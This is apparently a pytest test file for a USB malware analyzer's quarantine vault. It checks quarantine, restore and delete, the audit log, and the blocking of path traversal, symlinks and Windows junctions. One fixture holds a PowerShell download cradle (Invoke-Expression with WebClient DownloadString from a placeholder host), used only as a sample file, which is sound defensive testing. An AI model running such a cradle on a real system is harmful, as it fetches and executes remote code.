import hashlib
import os
import sqlite3
import subprocess
from contextlib import closing
from pathlib import Path

import pytest

from usb_analyzer.policy.models import PolicyMode
from usb_analyzer.storage_scanner.quarantine import (
    QuarantineIntegrityError,
    QuarantineRecord,
    QuarantineVault,
)


def test_quarantine_restore_and_delete_lifecycle(tmp_path: Path) -> None:
    usb_root = tmp_path / "usb_e"
    sub_dir = usb_root / "nested"
    sub_dir.mkdir(parents=True)

    sample = sub_dir / "payload.ps1"
    raw_bytes = b"Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.invalid/p')"
    sample.write_bytes(raw_bytes)
    expected_sha = hashlib.sha256(raw_bytes).hexdigest()

    vault_dir = tmp_path / "vault"
    db_path = tmp_path / "usb_analyzer.db"
    vault = QuarantineVault(vault_dir, db_path)

    # 1. Quarantine file
    record = vault.quarantine_file(
        sample,
        allowed_roots=[usb_root],
        device_id="USBSTOR\\DISK\\TEST_001",
        reason="YARA match PowerShell_Download_Cradle",
        classification="confirmed_malicious",
        confidence="high",
        evidence=[{"rule": "PowerShell_Download_Cradle"}],
        policy_mode=PolicyMode.ENFORCE,
    )
    assert isinstance(record, QuarantineRecord)
    assert record.status == "quarantined"
    assert record.sha256 == expected_sha
    assert record.size_bytes == len(raw_bytes)
    assert record.original_filename == "payload.ps1"
    assert not sample.exists()

    quar_file = Path(record.quarantine_path)
    assert quar_file.is_file()
    assert quar_file.parent.resolve() == vault_dir.resolve()
    assert quar_file.read_bytes() == raw_bytes

    if os.name != "nt":
        assert (quar_file.stat().st_mode & 0o777) == 0o600

    listed = vault.list_records(status="quarantined")
    assert len(listed) == 1
    assert listed[0].id == record.id

    # 2. Restore file back to removable root
    restored = vault.restore_file(record.id, allowed_roots=[usb_root])
    assert restored.status == "restored"
    assert restored.restored_at is not None
    assert sample.is_file()
    assert sample.read_bytes() == raw_bytes
    assert not quar_file.exists()

    # Cannot restore twice
    with pytest.raises(ValueError, match="cannot be restored"):
        vault.restore_file(record.id, allowed_roots=[usb_root])

    # 3. Quarantine again & explicitly delete from vault
    record2 = vault.quarantine_file(
        sample,
        allowed_roots=[usb_root],
        device_id="USBSTOR\\DISK\\TEST_001",
        reason="Re-quarantine for operator purge",
    )
    quar_file2 = Path(record2.quarantine_path)
    assert quar_file2.is_file()

    deleted = vault.delete_record(record2.id)
    assert deleted.status == "deleted"
    assert deleted.deleted_at is not None
    assert not quar_file2.exists()
    assert not sample.exists()

    # Verify audit_log rows written cleanly via closing()
    with closing(sqlite3.connect(db_path)) as conn:
        actions = [
            row[0]
            for row in conn.execute("SELECT action FROM audit_log ORDER BY rowid ASC").fetchall()
        ]
    # Every QuarantineState transition (contract C1) is audited, including the intermediate
    # PENDING/RESTORING states and the post-commit source removal.
    assert actions == [
        "quarantine.pending",
        "quarantine.isolate",
        "quarantine.source_removed",
        "quarantine.restoring",
        "quarantine.restore",
        "quarantine.pending",
        "quarantine.isolate",
        "quarantine.source_removed",
        "quarantine.delete",
    ]


def test_quarantine_refuses_audit_only_and_outside_roots_and_traversal(tmp_path: Path) -> None:
    usb_root = tmp_path / "usb_e"
    outside_dir = tmp_path / "host_c"
    usb_root.mkdir()
    outside_dir.mkdir()

    usb_file = usb_root / "bad.exe"
    usb_file.write_bytes(b"evil")
    host_file = outside_dir / "system32.dll"
    host_file.write_bytes(b"host critical binary")

    vault = QuarantineVault(tmp_path / "vault", tmp_path / "vault.db")

    # 1. Refused in audit_only mode
    with pytest.raises(PermissionError, match="audit_only"):
        vault.quarantine_file(
            usb_file,
            allowed_roots=[usb_root],
            device_id="USBSTOR\\1",
            reason="Test audit_only refusal",
            policy_mode=PolicyMode.AUDIT_ONLY,
        )
    assert usb_file.read_bytes() == b"evil"
    assert vault.list_records() == []

    # 2. Refused outside allowed_roots
    with pytest.raises(ValueError, match="outside allowed"):
        vault.quarantine_file(
            host_file,
            allowed_roots=[usb_root],
            device_id="USBSTOR\\1",
            reason="Attempt host path escape",
        )
    assert host_file.read_bytes() == b"host critical binary"

    # 3. Refused on '..' path traversal
    traversal_path = usb_root / ".." / "host_c" / "system32.dll"
    with pytest.raises(ValueError, match="traversal"):
        vault.quarantine_file(
            traversal_path,
            allowed_roots=[usb_root],
            device_id="USBSTOR\\1",
            reason="Attempt traversal",
        )
    assert host_file.read_bytes() == b"host critical binary"


def test_quarantine_blocks_symlinks_and_windows_junctions(tmp_path: Path) -> None:
    usb_root = tmp_path / "usb_e"
    outside_dir = tmp_path / "outside"
    usb_root.mkdir()
    outside_dir.mkdir()
    secret = outside_dir / "secret.txt"
    secret.write_text("do not touch", encoding="utf-8")

    vault = QuarantineVault(tmp_path / "vault", tmp_path / "vault.db")

    file_link = usb_root / "link.txt"
    symlink_supported = True
    try:
        file_link.symlink_to(secret)
    except OSError:
        symlink_supported = False

    tested_any = False
    if symlink_supported:
        tested_any = True
        with pytest.raises(ValueError, match="Symlinks and reparse points"):
            vault.quarantine_file(
                file_link,
                allowed_roots=[usb_root],
                device_id="USBSTOR\\1",
                reason="Symlink test",
            )
        assert secret.read_text(encoding="utf-8") == "do not touch"

    if os.name == "nt":
        junction = usb_root / "junc_dir"
        cmd_exe = Path(os.environ.get("SYSTEMROOT", r"C:\Windows")) / "System32" / "cmd.exe"
        res = subprocess.run(  # noqa: S603
            [str(cmd_exe), "/c", "mklink", "/J", str(junction), str(outside_dir)],
            capture_output=True,
            text=True,
            check=False,
        )
        if res.returncode == 0:
            tested_any = True
            try:
                with pytest.raises(ValueError, match=r"(?:Symlinks and reparse points|outside allowed removable roots)"):
                    vault.quarantine_file(
                        junction / "secret.txt",
                        allowed_roots=[usb_root],
                        device_id="USBSTOR\\1",
                        reason="Junction escape test",
                    )
                assert secret.read_text(encoding="utf-8") == "do not touch"
            finally:
                junction.rmdir()

    if not tested_any:
        pytest.skip("Neither symlinks nor Windows directory junctions are available in this environment")


def test_restore_verifies_sha256_and_never_overwrites_existing_target(tmp_path: Path) -> None:
    usb_root = tmp_path / "usb_e"
    usb_root.mkdir()
    target = usb_root / "doc.bin"
    target.write_bytes(b"original-content")

    vault = QuarantineVault(tmp_path / "vault", tmp_path / "vault.db")
    record = vault.quarantine_file(
        target,
        allowed_roots=[usb_root],
        device_id="USBSTOR\\1",
        reason="Test integrity",
    )

    # 1. Existing target collision -> FileExistsError (never overwrites!)
    target.write_bytes(b"new-user-file")
    with pytest.raises(FileExistsError, match="overwrite"):
        vault.restore_file(record.id, allowed_roots=[usb_root])
    assert target.read_bytes() == b"new-user-file"
    target.unlink()

    # 2. Restore outside allowed_roots -> ValueError
    other_root = tmp_path / "other_usb"
    other_root.mkdir()
    with pytest.raises(ValueError, match="outside allowed"):
        vault.restore_file(record.id, allowed_roots=[other_root])

    # 3. Tamper with .quar file -> QuarantineIntegrityError
    quar_path = Path(record.quarantine_path)
    os.chmod(quar_path, 0o600)
    quar_path.write_bytes(b"tampered-bytes!!")
    with pytest.raises(QuarantineIntegrityError, match="SHA-256 mismatch"):
        vault.restore_file(record.id, allowed_roots=[usb_root])
    assert not target.exists()

    # 4. Alias delete_quarantined cleans up tampered artifact
    deleted = vault.delete_quarantined(record.id)
    assert deleted.status == "deleted"
    assert not quar_path.exists()


def test_quarantine_cross_drive_restore_and_unified_audit_log(tmp_path: Path) -> None:
    from usb_analyzer.core.database import EventStore

    db_path = tmp_path / "shared.db"
    vault = QuarantineVault(tmp_path / "vault", db_path)
    # Unified schema lets EventStore read audit_log without incompatible DDL (ISS-FUNC-01)
    store = EventStore(db_path)

    orig_usb = tmp_path / "usb_drive_e"
    sub = orig_usb / "tools"
    sub.mkdir(parents=True)
    mal = sub / "drop.vbs"
    mal.write_bytes(b"rem test")

    rec = vault.quarantine_file(mal, allowed_roots=[orig_usb], device_id="USBSTOR\\1", reason="Test restore")
    remount_usb = tmp_path / "usb_drive_f"
    remount_usb.mkdir()

    restored = vault.restore_file(
        rec.id,
        allowed_roots=[remount_usb],
        target_dir=remount_usb,
        actor="tester",
    )
    assert restored.status == "restored"
    restored_file = remount_usb / "tools" / "drop.vbs"
    assert restored_file.read_bytes() == b"rem test"
    assert not Path(rec.quarantine_path).exists()
    audit = store.list_audit_log()
    assert any(entry["action"] == "quarantine.restore" for entry in audit)


@pytest.mark.skipif(os.name != "nt", reason="Windows volume mount points only exist on Windows")
def test_quarantine_and_restore_support_verified_removable_volume_mount_points_only(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import ctypes

    from usb_analyzer.storage_scanner import quarantine as q

    usb_backing = tmp_path / "usb_backing"
    usb_backing.mkdir()
    payload = b"removable-volume-mount-payload"
    mount_point = tmp_path / "usb_mount"

    cmd_exe = Path(os.environ.get("SYSTEMROOT", r"C:\Windows")) / "System32" / "cmd.exe"
    res = subprocess.run(  # noqa: S603
        [str(cmd_exe), "/c", "mklink", "/J", str(mount_point), str(usb_backing)],
        capture_output=True,
        text=True,
        check=False,
    )
    if res.returncode != 0:
        pytest.skip("NTFS reparse points unavailable in this environment")

    try:
        # 1. Unmocked real NTFS directory junction is NOT a volume mount point and must be rejected.
        assert q._is_removable_volume_mount_point(mount_point) is False
        vault = QuarantineVault(tmp_path / "vault", tmp_path / "vault.db")
        with pytest.raises(ValueError, match="reparse point"):
            vault._resolve_allowed_roots([mount_point])

        # 2. Simulate a real volume mount point targeting \\?\Volume{...}\ with DRIVE_REMOVABLE vs DRIVE_FIXED.
        vol_guid = r"\\?\Volume{11111111-2222-3333-4444-555555555555}" + "\\"
        drive_type_state = {"value": 3}  # DRIVE_FIXED initially

        class _FakeKernel32:
            class _GetVol:
                argtypes: list[object] = []
                restype: object = None

                def __call__(self, lpszFileName: str, lpszVolumeName: object, cchBufferLength: int) -> int:
                    if os.path.normcase(lpszFileName.rstrip("\\")) == os.path.normcase(str(mount_point)):
                        lpszVolumeName.value = vol_guid  # type: ignore[attr-defined]
                        return 1
                    return 0

            class _GetType:
                argtypes: list[object] = []
                restype: object = None

                def __call__(self, root: str) -> int:
                    if root == vol_guid:
                        return drive_type_state["value"]
                    return 0

            GetVolumeNameForVolumeMountPointW = _GetVol()
            GetDriveTypeW = _GetType()

        real_windll = ctypes.WinDLL

        def _fake_windll(name: str, **kwargs: object) -> object:
            if name.lower() == "kernel32":
                return _FakeKernel32()
            return real_windll(name, **kwargs)  # type: ignore[arg-type]

        monkeypatch.setattr(ctypes, "WinDLL", _fake_windll)

        # Fixed-volume mount point (DRIVE_FIXED = 3) must still be rejected.
        assert q._is_removable_volume_mount_point(mount_point) is False
        with pytest.raises(ValueError, match="reparse point"):
            vault._resolve_allowed_roots([mount_point])

        # Genuine removable volume mount point (DRIVE_REMOVABLE = 2) is accepted for quarantine and restore.
        drive_type_state["value"] = 2
        assert q._is_removable_volume_mount_point(mount_point) is True

        sample = mount_point / "nested" / "payload.ps1"
        sample.parent.mkdir()
        sample.write_bytes(payload)

        rec = vault.quarantine_file(
            sample,
            allowed_roots=[mount_point],
            device_id="USBSTOR\\DISK\\MOUNT_01",
            reason="Removable mount test",
        )
        assert rec.status == "quarantined"
        assert not sample.exists()

        restored = vault.restore_file(rec.id, allowed_roots=[], target_dir=str(mount_point))
        assert restored.status == "restored"
        assert (mount_point / "nested" / "payload.ps1").read_bytes() == payload

        # An arbitrary nested directory junction inside the removable mount point is STILL rejected
        # (both when pointing outside and when pointing inside the mount point).
        evil_outside = tmp_path / "evil_outside"
        evil_outside.mkdir()
        (evil_outside / "secret.txt").write_bytes(b"secret")
        nested_junc = mount_point / "nested_junc"
        res2 = subprocess.run(  # noqa: S603
            [str(cmd_exe), "/c", "mklink", "/J", str(nested_junc), str(evil_outside)],
            capture_output=True,
            text=True,
            check=False,
        )
        if res2.returncode == 0:
            try:
                with pytest.raises(ValueError, match="outside allowed"):
                    vault.quarantine_file(
                        nested_junc / "secret.txt",
                        allowed_roots=[mount_point],
                        device_id="USBSTOR\\DISK\\MOUNT_01",
                        reason="Nested junction escape",
                    )
            finally:
                nested_junc.rmdir()

        inner_dir = mount_point / "inner"
        inner_dir.mkdir()
        (inner_dir / "target.txt").write_bytes(b"inner-secret")
        inner_junc = mount_point / "inner_junc"
        res3 = subprocess.run(  # noqa: S603
            [str(cmd_exe), "/c", "mklink", "/J", str(inner_junc), str(inner_dir)],
            capture_output=True,
            text=True,
            check=False,
        )
        if res3.returncode == 0:
            try:
                with pytest.raises(ValueError, match="reparse point"):
                    vault.quarantine_file(
                        inner_junc / "target.txt",
                        allowed_roots=[mount_point],
                        device_id="USBSTOR\\DISK\\MOUNT_01",
                        reason="Inner junction escape",
                    )
            finally:
                inner_junc.rmdir()
    finally:
        mount_point.rmdir()
